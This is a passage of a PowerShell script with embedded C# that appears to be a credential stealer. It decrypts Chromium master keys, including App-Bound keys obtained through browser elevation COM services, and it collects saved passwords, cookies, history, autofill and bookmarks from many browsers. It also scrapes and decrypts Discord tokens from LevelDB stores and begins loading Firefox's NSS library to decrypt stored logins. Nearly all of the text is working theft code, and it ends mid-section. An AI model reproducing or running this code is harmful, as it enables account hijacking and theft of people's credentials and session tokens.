    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern long sqlite3_column_int64(IntPtr statement, int column);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_text(IntPtr statement, int column);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_blob(IntPtr statement, int column);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_bytes(IntPtr statement, int column);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_errmsg(IntPtr db);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_finalize(IntPtr statement);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_close(IntPtr db);

    static string Error(IntPtr db)
    {
        IntPtr p = sqlite3_errmsg(db);
        return p == IntPtr.Zero
            ? "SQLite error"
            : Marshal.PtrToStringAnsi(p);
    }

    static byte[] CopyBytes(IntPtr pointer, int length)
    {
        if (pointer == IntPtr.Zero || length <= 0)
            return new byte[0];

        byte[] data = new byte[length];
        Marshal.Copy(pointer, data, 0, length);
        return data;
    }

    public static List<object[]> Query(string path, string sql)
    {
        IntPtr db = IntPtr.Zero;
        IntPtr statement = IntPtr.Zero;
        List<object[]> rows = new List<object[]>();

        try
        {
            int result = sqlite3_open16(path, out db);

            if (result != 0)
                throw new Exception("sqlite3_open16: " + result);

            result = sqlite3_prepare16_v2(
                db, sql, -1, out statement, IntPtr.Zero);

            if (result != 0)
                throw new Exception(Error(db));

            while ((result = sqlite3_step(statement)) == 100)
            {
                int count = sqlite3_column_count(statement);
                object[] row = new object[count];

                for (int index = 0; index < count; index++)
                {
                    int type = sqlite3_column_type(statement, index);
                    int length = sqlite3_column_bytes(statement, index);

                    if (type == 1)
                        row[index] = sqlite3_column_int64(statement, index);
                    else if (type == 3)
                        row[index] = Encoding.UTF8.GetString(
                            CopyBytes(
                                sqlite3_column_text(statement, index),
                                length));
                    else if (type == 4)
                        row[index] = CopyBytes(
                            sqlite3_column_blob(statement, index), length);
                    else if (type == 5)
                        row[index] = null;
                    else
                        row[index] = Convert.ToString(length);
                }

                rows.Add(row);
            }

            if (result != 101)
                throw new Exception(Error(db));

            return rows;
        }
        finally
        {
            if (statement != IntPtr.Zero)
                sqlite3_finalize(statement);

            if (db != IntPtr.Zero)
                sqlite3_close(db);
        }
    }
}

public static class HmaAesGcm
{
    [StructLayout(LayoutKind.Sequential)]
    struct AuthInfo
    {
        public int cbSize;
        public int dwInfoVersion;
        public IntPtr pbNonce;
        public int cbNonce;
        public IntPtr pbAuthData;
        public int cbAuthData;
        public IntPtr pbTag;
        public int cbTag;
        public IntPtr pbMacContext;
        public int cbMacContext;
        public int cbAAD;
        public ulong cbAAD64;
        public long cbData;
        public int dwFlags;
    }

    [DllImport("bcrypt.dll")]
    static extern int BCryptOpenAlgorithmProvider(
        out IntPtr algorithm, string id,
        string implementation, int flags);

    [DllImport("bcrypt.dll")]
    static extern int BCryptSetProperty(
        IntPtr obj, string property,
        byte[] value, int length, int flags);

    [DllImport("bcrypt.dll")]
    static extern int BCryptGenerateSymmetricKey(
        IntPtr algorithm, out IntPtr key,
        IntPtr keyObject, int keyObjectLength,
        byte[] secret, int secretLength, int flags);

    [DllImport("bcrypt.dll")]
    static extern int BCryptEncrypt(
        IntPtr key, byte[] input, int inputLength,
        ref AuthInfo info, byte[] iv, int ivLength,
        byte[] output, int outputLength,
        out int resultLength, int flags);

    [DllImport("bcrypt.dll")]
    static extern int BCryptDestroyKey(IntPtr key);

    [DllImport("bcrypt.dll")]
    static extern int BCryptCloseAlgorithmProvider(
        IntPtr algorithm, int flags);

    static IntPtr Allocate(byte[] data)
    {
        if (data == null || data.Length == 0)
            return IntPtr.Zero;

        IntPtr pointer = Marshal.AllocHGlobal(data.Length);
        Marshal.Copy(data, 0, pointer, data.Length);
        return pointer;
    }

    static void Check(int status, string operation)
    {
        if (status != 0)
            throw new Exception(
                operation + " NTSTATUS 0x" + status.ToString("X8"));
    }

    public static byte[] Decrypt(
        byte[] keyBytes, byte[] nonce,
        byte[] ciphertext, byte[] tag)
    {
        IntPtr algorithm = IntPtr.Zero;
        IntPtr key = IntPtr.Zero;
        IntPtr noncePointer = IntPtr.Zero;
        IntPtr tagPointer = IntPtr.Zero;

        try
        {
            Check(BCryptOpenAlgorithmProvider(
                out algorithm, "AES", null, 0), "Open");

            byte[] mode = Encoding.Unicode.GetBytes(
                "ChainingModeGCM\0");

            Check(BCryptSetProperty(
                algorithm, "ChainingMode",
                mode, mode.Length, 0), "SetProperty");

            Check(BCryptGenerateSymmetricKey(
                algorithm, out key, IntPtr.Zero, 0,
                keyBytes, keyBytes.Length, 0), "GenerateKey");

            noncePointer = Allocate(nonce);
            tagPointer = Allocate(tag);

            AuthInfo info = new AuthInfo();
            info.cbSize = Marshal.SizeOf(typeof(AuthInfo));
            info.dwInfoVersion = 1;
            info.pbNonce = noncePointer;
            info.cbNonce = nonce.Length;
            info.pbTag = tagPointer;
            info.cbTag = tag.Length;

            int length;

            Check(BCryptEncrypt(
                key, ciphertext, ciphertext.Length, ref info,
                null, 0, null, 0, out length, 0), "EncryptSize");

            byte[] plain = new byte[length];

            Check(BCryptEncrypt(
                key, ciphertext, ciphertext.Length, ref info,
                null, 0, plain, plain.Length, out length, 0),
                "Encrypt");

            return plain;
        }
        finally
        {
            if (key != IntPtr.Zero)
                BCryptDestroyKey(key);

            if (algorithm != IntPtr.Zero)
                BCryptCloseAlgorithmProvider(algorithm, 0);

            if (noncePointer != IntPtr.Zero)
                Marshal.FreeHGlobal(noncePointer);

            if (tagPointer != IntPtr.Zero)
                Marshal.FreeHGlobal(tagPointer);
        }
    }
}

public static class HmaElevator
{
    [ComImport]
    [Guid("A949CB4E-CBE9-4C05-90FE-700CA4D2C246")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IChromeElevator
    {
        [PreserveSig]
        int DecryptData(
            IntPtr ciphertext, int ciphertextLength,
            out IntPtr plaintext, out int plaintextLength);
    }

    [ComImport]
    [Guid("C9C2B807-7731-4F34-81B7-44FF7779522B")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IEdgeElevator
    {
        [PreserveSig]
        int DecryptData(
            IntPtr ciphertext, int ciphertextLength,
            out IntPtr plaintext, out int plaintextLength);
    }

    public static byte[] DecryptKey(
        string browser, byte[] encrypted)
    {
        Guid classId;
        bool edge = browser.Equals(
            "Edge", StringComparison.OrdinalIgnoreCase);

        if (edge)
            classId = new Guid(
                "1FCBE96C-1697-43AF-9140-2897C7C69767");
        else if (browser.Equals(
            "Brave", StringComparison.OrdinalIgnoreCase))
            classId = new Guid(
                "576B31AF-6369-4B6B-8560-E5B203A97A8B");
        else
            classId = new Guid(
                "708860E0-F641-4611-8895-7D867DD3675B");

        Type type = Type.GetTypeFromCLSID(classId, true);
        object instance = Activator.CreateInstance(type);
        IntPtr input = IntPtr.Zero;
        IntPtr output = IntPtr.Zero;

        try
        {
            input = Marshal.AllocHGlobal(encrypted.Length);
            Marshal.Copy(encrypted, 0, input, encrypted.Length);

            int length;
            int status;

            if (edge)
            {
                IEdgeElevator service =
                    (IEdgeElevator)instance;

                status = service.DecryptData(
                    input, encrypted.Length,
                    out output, out length);
            }
            else
            {
                IChromeElevator service =
                    (IChromeElevator)instance;

                status = service.DecryptData(
                    input, encrypted.Length,
                    out output, out length);
            }

            if (status != 0)
                throw new Exception(
                    "Elevation service HRESULT 0x" +
                    status.ToString("X8"));

            if (output == IntPtr.Zero || length <= 0)
                throw new Exception(
                    "Elevation service returned no key.");

            byte[] plaintext = new byte[length];
            Marshal.Copy(output, plaintext, 0, length);
            return plaintext;
        }
        finally
        {
            if (input != IntPtr.Zero)
                Marshal.FreeHGlobal(input);

            if (output != IntPtr.Zero)
                Marshal.FreeCoTaskMem(output);

            if (instance != null &&
                Marshal.IsComObject(instance))
                Marshal.ReleaseComObject(instance);
        }
    }
}
'@
    }
}
catch {
    [void]$HmaErrors.Add(
        "Native Chromium support: " +
        $_.Exception.GetBaseException().Message
    )
}

# ============================================================================
# FIREFOX NSS SUPPORT
# ============================================================================

$FirefoxNssSource = @'
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;

public sealed class HmaNss : IDisposable
{
    [StructLayout(LayoutKind.Sequential)]
    private struct SECItem
    {
        public int type;
        public IntPtr data;
        public uint len;
    }

    [DllImport("kernel32.dll", CharSet=CharSet.Unicode,
        SetLastError=true)]
    private static extern IntPtr LoadLibrary(string path);

    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)]
    private static extern bool SetDllDirectory(string path);

    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl,
        CharSet=CharSet.Ansi)]
    private static extern int NSS_Init(string directory);

    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern int NSS_Shutdown();

    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern IntPtr PK11_GetInternalKeySlot();

    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern void PK11_FreeSlot(IntPtr slot);

    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl,
        CharSet=CharSet.Ansi)]
    private static extern int PK11_CheckUserPassword(
        IntPtr slot, string password);

    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern int PK11_Authenticate(
        IntPtr slot, int loadCerts, IntPtr context);

    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern int PK11SDR_Decrypt(
        ref SECItem input, ref SECItem output, IntPtr context);

    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern void SECITEM_ZfreeItem(
        ref SECItem item, int freeItem);

    private IntPtr slot = IntPtr.Zero;
    private bool initialized;
    private bool disposed;

    public HmaNss(
        string browserDirectory,
        string profileDirectory,
        string primaryPassword)
    {
        SetDllDirectory(browserDirectory);

        string mozglue = Path.Combine(
            browserDirectory, "mozglue.dll");

        string nss = Path.Combine(
            browserDirectory, "nss3.dll");

        if (File.Exists(mozglue) &&
            LoadLibrary(mozglue) == IntPtr.Zero)
        {
            throw new Exception(
                "Could not load mozglue.dll. Win32 error: " +
                Marshal.GetLastWin32Error());
        }

        if (LoadLibrary(nss) == IntPtr.Zero)
        {
            throw new Exception(
                "Could not load nss3.dll. Check 64-bit PowerShell. " +
                "Win32 error: " + Marshal.GetLastWin32Error());
        }

        if (NSS_Init(profileDirectory) != 0)
            throw new Exception("NSS_Init failed.");

        initialized = true;
        slot = PK11_GetInternalKeySlot();

        if (slot == IntPtr.Zero)
            throw new Exception("PK11_GetInternalKeySlot failed.");

        string password = primaryPassword ?? "";

        if (PK11_CheckUserPassword(slot, password) != 0)
        {
            PK11_Authenticate(slot, 1, IntPtr.Zero);

            if (PK11_CheckUserPassword(slot, password) != 0)
            {
                throw new Exception(
                    "Firefox Primary Password is incorrect or required.");
            }
        }
    }

    public string Decrypt(string base64)
    {
        if (disposed)
            throw new ObjectDisposedException("HmaNss");

        if (string.IsNullOrEmpty(base64))
            return "";

        byte[] encrypted = Convert.FromBase64String(base64);
        IntPtr inputPointer = IntPtr.Zero;
        SECItem input = new SECItem();
        SECItem output = new SECItem();

        try
        {
            inputPointer = Marshal.AllocHGlobal(encrypted.Length);
            Marshal.Copy(
                encrypted, 0, inputPointer, encrypted.Length);

            input.type = 0;
            input.data = inputPointer;
            input.len = (uint)encrypted.Length;

            int status = PK11SDR_Decrypt(
                ref input, ref output, IntPtr.Zero);

            if (status != 0)
                throw new Exception("PK11SDR_Decrypt failed.");

            if (output.data == IntPtr.Zero || output.len == 0)
                return "";

            byte[] plaintext = new byte[output.len];
            Marshal.Copy(
                output.data, plaintext, 0, plaintext.Length);

            return Encoding.UTF8.GetString(plaintext);
        }
        finally
        {
            if (output.data != IntPtr.Zero)
                SECITEM_ZfreeItem(ref output, 0);

            if (inputPointer != IntPtr.Zero)
                Marshal.FreeHGlobal(inputPointer);
        }
    }

    public void Dispose()
    {
        if (disposed)
            return;

        if (slot != IntPtr.Zero)
        {
            PK11_FreeSlot(slot);
            slot = IntPtr.Zero;
        }

        if (initialized)
        {
            NSS_Shutdown();
            initialized = false;
        }

        disposed = true;
    }
}
'@

if (-not ("HmaNss" -as [type])) {
    try {
        Add-Type -TypeDefinition $FirefoxNssSource -ErrorAction Stop
    }
    catch {
        [void]$HmaErrors.Add(
            "Firefox NSS compilation: " +
            $_.Exception.GetBaseException().Message
        )
    }
}

# ============================================================================
# BROWSER HELPER FUNCTIONS
# ============================================================================

$HmaWork = Join-Path $env:TEMP (
    "HmaBrowser_" + [guid]::NewGuid().ToString("N")
)

New-Item -ItemType Directory -Path $HmaWork -Force | Out-Null

$HmaPasswords = New-Object System.Collections.Generic.List[object]
$HmaCookies = New-Object System.Collections.Generic.List[object]
$HmaHistory = New-Object System.Collections.Generic.List[object]
$HmaAutofill = New-Object System.Collections.Generic.List[object]
$HmaBookmarks = New-Object System.Collections.Generic.List[object]
$HmaDiscord = @{}

function Unprotect-HmaDpapi {
    param([byte[]]$Bytes)

    if (-not $Bytes -or $Bytes.Length -eq 0) {
        return $null
    }

    try {
        $Plain = [System.Security.Cryptography.ProtectedData]::Unprotect(
            $Bytes,
            $null,
            "CurrentUser"
        )

        return ,$Plain
    }
    catch {
        return $null
    }
}

function Remove-HmaAppbPrefix {
    param([byte[]]$Bytes)

    if ($Bytes -and $Bytes.Length -gt 4 -and
        [Text.Encoding]::ASCII.GetString($Bytes, 0, 4) -eq "APPB") {

        $Result = New-Object byte[] ($Bytes.Length - 4)
        [Array]::Copy($Bytes, 4, $Result, 0, $Result.Length)
        return ,$Result
    }

    return ,$Bytes
}

function Get-HmaChromiumKeys {
    param(
        [string]$BrowserName,
        [string]$LocalState
    )

    $Result = @{
        Master       = $null
        AppBound     = $null
        AppBoundNote = ""
    }

    if (-not (Test-Path -LiteralPath $LocalState)) {
        return $Result
    }

    try {
        $State = Get-Content `
            -LiteralPath $LocalState `
            -Raw `
            -ErrorAction Stop |
            ConvertFrom-Json -ErrorAction Stop

        if ($State.os_crypt.encrypted_key) {
            $Bytes = [Convert]::FromBase64String(
                $State.os_crypt.encrypted_key
            )

            if ($Bytes.Length -gt 5 -and
                [Text.Encoding]::ASCII.GetString(
                    $Bytes, 0, 5) -eq "DPAPI") {

                $Temporary = New-Object byte[] ($Bytes.Length - 5)
                [Array]::Copy(
                    $Bytes, 5, $Temporary, 0, $Temporary.Length
                )
                $Bytes = $Temporary
            }

            $Result.Master = Unprotect-HmaDpapi $Bytes
        }

        if ($State.os_crypt.app_bound_encrypted_key) {
            $Bytes = [Convert]::FromBase64String(
                $State.os_crypt.app_bound_encrypted_key
            )

            $Bytes = Remove-HmaAppbPrefix $Bytes
            $Plain = Unprotect-HmaDpapi $Bytes
            $Plain = Remove-HmaAppbPrefix $Plain

            if ($Plain -and $Plain.Length -eq 32) {
                $Result.AppBound = $Plain
            }
            elseif ($Plain) {
                try {
                    $Elevated = [HmaElevator]::DecryptKey(
                        $BrowserName,
                        [byte[]]$Plain
                    )

                    $Elevated = Remove-HmaAppbPrefix $Elevated

                    if ($Elevated -and $Elevated.Length -eq 32) {
                        $Result.AppBound = $Elevated
                    }
                    else {
                        $Result.AppBoundNote =
                            "Elevation service returned an unexpected key length."
                    }
                }
                catch {
                    $Result.AppBoundNote =
                        "App-Bound elevation: " +
                        $_.Exception.GetBaseException().Message
                }
            }
        }
    }
    catch {
        $Result.AppBoundNote = $_.Exception.GetBaseException().Message
    }

    return $Result
}

function Unprotect-HmaChromiumValue {
    param(
        [byte[]]$Blob,
        [byte[]]$MasterKey,
        [byte[]]$AppBoundKey,
        [switch]$CookieValue
    )

    if (-not $Blob -or $Blob.Length -eq 0) {
        return ""
    }

    try {
        $Prefix = ""

        if ($Blob.Length -ge 3) {
            $Prefix = [Text.Encoding]::ASCII.GetString($Blob, 0, 3)
        }

        if ($Prefix -eq "v10" -or
            $Prefix -eq "v11" -or
            $Prefix -eq "v20") {

            $UseKey = $MasterKey

            if ($Prefix -eq "v20") {
                $UseKey = $AppBoundKey

                if (-not $UseKey) {
                    return "[v20 App-Bound: elevation service/key required]"
                }
            }

            if (-not $UseKey) {
                return "[no Chromium master key]"
            }

            if ($Blob.Length -lt 31) {
                return "[encrypted value too short]"
            }

            $Nonce = New-Object byte[] 12
            [Array]::Copy($Blob, 3, $Nonce, 0, 12)

            $CipherLength = $Blob.Length - 31
            $Cipher = New-Object byte[] $CipherLength
            [Array]::Copy($Blob, 15, $Cipher, 0, $CipherLength)

            $Tag = New-Object byte[] 16
            [Array]::Copy(
                $Blob,
                $Blob.Length - 16,
                $Tag,
                0,
                16
            )

            $Plain = [HmaAesGcm]::Decrypt(
                $UseKey,
                $Nonce,
                $Cipher,
                $Tag
            )

            # Newer App-Bound cookies can have a 32-byte host-hash prefix.
            if ($CookieValue -and
                $Prefix -eq "v20" -and
                $Plain.Length -gt 32) {

                $Trimmed = New-Object byte[] ($Plain.Length - 32)
                [Array]::Copy(
                    $Plain, 32, $Trimmed, 0, $Trimmed.Length
                )
                $Plain = $Trimmed
            }

            return [Text.Encoding]::UTF8.GetString([byte[]]$Plain)
        }

        $Plain = Unprotect-HmaDpapi $Blob

        if ($Plain) {
            return [Text.Encoding]::UTF8.GetString($Plain)
        }

        return "[unsupported encryption]"
    }
    catch {
        return "[decrypt failed: $($_.Exception.GetBaseException().Message)]"
    }
}

function Invoke-HmaSqlCopy {
    param(
        [string]$Database,
        [string]$Query
    )

    $Destination = Join-Path $HmaWork (
        [guid]::NewGuid().ToString("N") + ".db"
    )

    Copy-Item `
        -LiteralPath $Database `
        -Destination $Destination `
        -Force `
        -ErrorAction Stop

    foreach ($Suffix in "-wal", "-shm") {
        if (Test-Path -LiteralPath ($Database + $Suffix)) {
            try {
                Copy-Item `
                    -LiteralPath ($Database + $Suffix) `
                    -Destination ($Destination + $Suffix) `
                    -Force `
                    -ErrorAction Stop
            }
            catch {}
        }
    }

    return [HmaSql]::Query($Destination, $Query)
}

function Test-HmaImportantHost {
    param([string]$Name)

    if (-not $Name) {
        return $false
    }

    $Name = $Name.TrimStart(".").ToLowerInvariant()

    foreach ($Domain in @(
        "discord.com", "discordapp.com",
        "microsoft.com", "microsoftonline.com",
        "live.com", "live.net",
        "xbox.com", "minecraft.net",
        "google.com", "youtube.com",
        "outlook.com", "office.com",
        "github.com", "roblox.com"
    )) {
        if ($Name -eq $Domain -or
            $Name.EndsWith("." + $Domain)) {

            return $true
        }
    }

    return $false
}

function Get-HmaBrowserProfiles {
    param([string]$Root)

    $Profiles = New-Object System.Collections.Generic.List[string]

    if ((Test-Path -LiteralPath (Join-Path $Root "Login Data")) -or
        (Test-Path -LiteralPath (Join-Path $Root "Network\Cookies")) -or
        (Test-Path -LiteralPath (Join-Path $Root "Cookies"))) {

        $Profiles.Add($Root)
    }

    foreach ($Directory in @(
        Get-ChildItem `
            -LiteralPath $Root `
            -Directory `
            -ErrorAction SilentlyContinue
    )) {
        if ($Directory.Name -notmatch
            "^(Default|Profile \d+|Guest Profile)$") {
            continue
        }

        if ((Test-Path -LiteralPath (
                Join-Path $Directory.FullName "Login Data")) -or
            (Test-Path -LiteralPath (
                Join-Path $Directory.FullName "Network\Cookies")) -or
            (Test-Path -LiteralPath (
                Join-Path $Directory.FullName "Cookies"))) {

            $Profiles.Add($Directory.FullName)
        }
    }

    return $Profiles
}

function Read-HmaBookmarks {
    param(
        [string]$File,
        [string]$Browser,
        [string]$Profile
    )

    try {
        $Document = Get-Content `
            -LiteralPath $File `
            -Raw `
            -ErrorAction Stop |
            ConvertFrom-Json -ErrorAction Stop

        $Stack = New-Object System.Collections.Stack
        $Stack.Push($Document)

        while ($Stack.Count -gt 0) {
            $Node = $Stack.Pop()

            if ($null -eq $Node) {
                continue
            }

            if ($Node.type -eq "url" -and $Node.url) {
                [void]$HmaBookmarks.Add([PSCustomObject]@{
                    Browser = $Browser
                    Profile = $Profile
                    Name    = [string]$Node.name
                    Url     = [string]$Node.url
                })
            }

            if ($Node.children) {
                foreach ($Child in @($Node.children)) {
                    $Stack.Push($Child)
                }
            }

            foreach ($Property in $Node.PSObject.Properties) {
                if ($Property.Name -ne "children" -and
                    $Property.Value -is
                    [System.Management.Automation.PSCustomObject]) {

                    $Stack.Push($Property.Value)
                }
            }
        }
    }
    catch {
        [void]$HmaErrors.Add(
            "Bookmarks $Browser/$Profile : " + $_.Exception.Message
        )
    }
}

$HmaTokenPattern =
    "(?:mfa\.[A-Za-z0-9_-]{20,}|[A-Za-z0-9_-]{20,30}\.[A-Za-z0-9_-]{4,10}\.[A-Za-z0-9_-]{20,})"

function Add-HmaDiscordToken {
    param(
        [string]$Token,
        [string]$Source
    )

    if ([string]::IsNullOrWhiteSpace($Token)) {
        return
    }

    $Token = $Token.Trim().Trim('"', "'")

    if ($Token.Length -lt 30 -or
        $Token.Length -gt 1024 -or
        $Token -notmatch $HmaTokenPattern) {

        return
    }

    if (-not $HmaDiscord.ContainsKey($Token)) {
        $HmaDiscord[$Token] = [PSCustomObject]@{
            Token   = $Token
            Sources = New-Object System.Collections.ArrayList
            Info    = $null
            Error   = ""
        }
    }

    if (-not $HmaDiscord[$Token].Sources.Contains($Source)) {
        [void]$HmaDiscord[$Token].Sources.Add($Source)
    }
}

function Read-HmaLevelDb {
    param(
        [string]$LevelDb,
        [string]$Source,
        $Keys
    )

    if (-not (Test-Path -LiteralPath $LevelDb)) {
        return
    }

    foreach ($File in @(
        Get-ChildItem `
            -LiteralPath $LevelDb `
            -File `
            -ErrorAction SilentlyContinue |
            Where-Object {
                $_.Extension -in ".log", ".ldb" -and
                $_.Length -lt 20MB
            }
    )) {
        try {
            $Bytes = [IO.File]::ReadAllBytes($File.FullName)
            $Raw = [Text.Encoding]::GetEncoding(28591).GetString($Bytes)

            foreach ($Match in [regex]::Matches(
                $Raw,
                $HmaTokenPattern
            )) {
                Add-HmaDiscordToken $Match.Value $Source
            }

            foreach ($Match in [regex]::Matches(
                $Raw,
                "dQw4w9WgXcQ:[A-Za-z0-9+/=]+"
            )) {
                try {
                    $Encoded = $Match.Value.Substring(
                        "dQw4w9WgXcQ:".Length
                    )

                    $Encrypted = [Convert]::FromBase64String($Encoded)

                    $Plain = Unprotect-HmaChromiumValue `
                        -Blob $Encrypted `
                        -MasterKey $Keys.Master `
                        -AppBoundKey $Keys.AppBound

                    $TokenMatch = [regex]::Match(
                        $Plain,
                        $HmaTokenPattern
                    )

                    if ($TokenMatch.Success) {
                        Add-HmaDiscordToken $TokenMatch.Value $Source
                    }
                }
                catch {}
            }
        }
        catch {
            [void]$HmaErrors.Add(
                "LevelDB $Source/$($File.Name): " +
                $_.Exception.Message
            )
        }
    }
}

# ============================================================================
# CHROMIUM BROWSERS
# ============================================================================

$HmaBrowsers = @(
    @{ Name = "Chrome"; Root = "$env:LOCALAPPDATA\Google\Chrome\User Data" },
    @{ Name = "Edge"; Root = "$env:LOCALAPPDATA\Microsoft\Edge\User Data" },
    @{ Name = "Brave"; Root = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data" },
    @{ Name = "Opera"; Root = "$env:APPDATA\Opera Software\Opera Stable" },
    @{ Name = "Opera GX"; Root = "$env:APPDATA\Opera Software\Opera GX Stable" },
    @{ Name = "Opera Beta"; Root = "$env:APPDATA\Opera Software\Opera Next" },
    @{ Name = "Vivaldi"; Root = "$env:LOCALAPPDATA\Vivaldi\User Data" },
    @{ Name = "Chromium"; Root = "$env:LOCALAPPDATA\Chromium\User Data" },
    @{ Name = "Yandex"; Root = "$env:LOCALAPPDATA\Yandex\YandexBrowser\User Data" },
    @{ Name = "CocCoc"; Root = "$env:LOCALAPPDATA\CocCoc\Browser\User Data" },
    @{ Name = "Naver Whale"; Root = "$env:LOCALAPPDATA\Naver\Naver Whale\User Data" },
    @{ Name = "Arc"; Root = "$env:LOCALAPPDATA\Arc\User Data" },
    @{ Name = "Arc Store"; Root = "$env:LOCALAPPDATA\Packages\TheBrowserCompany.Arc_ttt1ap7aakyb4\LocalCache\Local\Arc\User Data" }
)

foreach ($Browser in $HmaBrowsers) {
    if (-not (Test-Path -LiteralPath $Browser.Root)) {
        continue
    }

    Write-Host ("Collecting " + $Browser.Name + "...") `
        -ForegroundColor DarkGray

    $Keys = Get-HmaChromiumKeys `
        -BrowserName $Browser.Name `
        -LocalState (Join-Path $Browser.Root "Local State")

    if ($Keys.AppBoundNote) {
        [void]$HmaErrors.Add(
            $Browser.Name + ": " + $Keys.AppBoundNote
        )
    }

    foreach ($Profile in @(
        Get-HmaBrowserProfiles $Browser.Root
    )) {
        $ProfileName = Split-Path $Profile -Leaf
        $Source = $Browser.Name + "/" + $ProfileName

        # ---------------- Passwords ----------------

        $LoginData = Join-Path $Profile "Login Data"

        if (Test-Path -LiteralPath $LoginData) {
            try {
                $Rows = @(
                    Invoke-HmaSqlCopy $LoginData `
                        "SELECT origin_url,username_value,password_value,date_created FROM logins"
                )

                foreach ($Row in $Rows) {
                    $Password = Unprotect-HmaChromiumValue `
                        -Blob ([byte[]]$Row[2]) `
                        -MasterKey $Keys.Master `
                        -AppBoundKey $Keys.AppBound

                    [void]$HmaPasswords.Add([PSCustomObject]@{
                        Browser     = $Browser.Name
                        Profile     = $ProfileName
                        Url         = [string]$Row[0]
                        Username    = [string]$Row[1]
                        Password    = $Password
                        DateCreated = [string]$Row[3]
                    })
                }
            }
            catch {
                [void]$HmaErrors.Add(
                    "Passwords $Source : " + $_.Exception.Message
                )
            }
        }

        # ---------------- Cookies ----------------

        $CookieDatabase = @(
            (Join-Path $Profile "Network\Cookies"),
            (Join-Path $Profile "Cookies")
        ) |
            Where-Object { Test-Path -LiteralPath $_ } |
            Select-Object -First 1

        if ($CookieDatabase) {
            try {
                $Rows = @(
                    Invoke-HmaSqlCopy $CookieDatabase `
                        "SELECT host_key,name,path,encrypted_value,expires_utc,is_secure,is_httponly FROM cookies"
                )

                foreach ($Row in $Rows) {
                    $HostName = [string]$Row[0]

                    $Value = Unprotect-HmaChromiumValue `
                        -Blob ([byte[]]$Row[3]) `
                        -MasterKey $Keys.Master `
                        -AppBoundKey $Keys.AppBound `
                        -CookieValue

                    [void]$HmaCookies.Add([PSCustomObject]@{
                        Browser   = $Browser.Name
                        Profile   = $ProfileName
                        Host      = $HostName
                        Name      = [string]$Row[1]
                        Path      = [string]$Row[2]
                        Value     = $Value
                        Expires   = [string]$Row[4]
                        Secure    = [string]$Row[5]
                        HttpOnly  = [string]$Row[6]
                        Important = Test-HmaImportantHost $HostName
                    })
                }
            }
            catch {
                [void]$HmaErrors.Add(
                    "Cookies $Source : " + $_.Exception.Message
                )
            }
        }

        # ---------------- History ----------------

        $HistoryDatabase = Join-Path $Profile "History"

        if (Test-Path -LiteralPath $HistoryDatabase) {
            try {
                $Rows = @(
                    Invoke-HmaSqlCopy $HistoryDatabase `
                        "SELECT url,title,visit_count,last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 1500"
                )

                foreach ($Row in $Rows) {
                    [void]$HmaHistory.Add([PSCustomObject]@{
                        Browser       = $Browser.Name
                        Profile       = $ProfileName
                        Url           = [string]$Row[0]
                        Title         = [string]$Row[1]
                        VisitCount    = [string]$Row[2]
                        LastVisitTime = [string]$Row[3]
                    })
                }
            }
            catch {
                [void]$HmaErrors.Add(
                    "History $Source : " + $_.Exception.Message
                )
            }
        }

        # ---------------- Autofill ----------------

        $WebData = Join-Path $Profile "Web Data"

        if (Test-Path -LiteralPath $WebData) {
            try {
                $Rows = @(
                    Invoke-HmaSqlCopy $WebData `
                        "SELECT name,value,count FROM autofill"
                )

                foreach ($Row in $Rows) {
                    [void]$HmaAutofill.Add([PSCustomObject]@{
                        Browser = $Browser.Name
                        Profile = $ProfileName
                        Field   = [string]$Row[0]
                        Value   = [string]$Row[1]
                        Count   = [string]$Row[2]
                    })
                }
            }
            catch {
                [void]$HmaErrors.Add(
                    "Autofill $Source : " + $_.Exception.Message
                )
            }
        }

        # ---------------- Bookmarks ----------------

        $BookmarkFile = Join-Path $Profile "Bookmarks"

        if (Test-Path -LiteralPath $BookmarkFile) {
            Read-HmaBookmarks `
                -File $BookmarkFile `
                -Browser $Browser.Name `
                -Profile $ProfileName
        }

        # ---------------- Discord Web Local Storage ----------------

        Read-HmaLevelDb `
            -LevelDb (Join-Path $Profile "Local Storage\leveldb") `
            -Source $Source `
            -Keys $Keys
    }
}

# ============================================================================
# DISCORD DESKTOP CLIENTS
# ============================================================================

foreach ($Installation in @(
    @{ Name = "Discord"; Folder = "discord" },
    @{ Name = "Discord Canary"; Folder = "discordcanary" },
    @{ Name = "Discord PTB"; Folder = "discordptb" },
    @{ Name = "Discord Development"; Folder = "discorddevelopment" }
)) {
    $Root = Join-Path $env:APPDATA $Installation.Folder

    if (-not (Test-Path -LiteralPath $Root)) {
        continue
    }

    $Keys = Get-HmaChromiumKeys `
        -BrowserName "Discord" `
        -LocalState (Join-Path $Root "Local State")

    Read-HmaLevelDb `
        -LevelDb (Join-Path $Root "Local Storage\leveldb") `
        -Source $Installation.Name `
        -Keys $Keys
}

# ============================================================================
# FIREFOX-BASED BROWSERS: COOKIES, HISTORY AND NSS PASSWORDS
# ============================================================================

$GeckoProducts = @(
    @{
        Name = "Firefox"
        Profiles = "$env:APPDATA\Mozilla\Firefox\Profiles"
        InstallDirs = @(
            "$env:ProgramFiles\Mozilla Firefox",
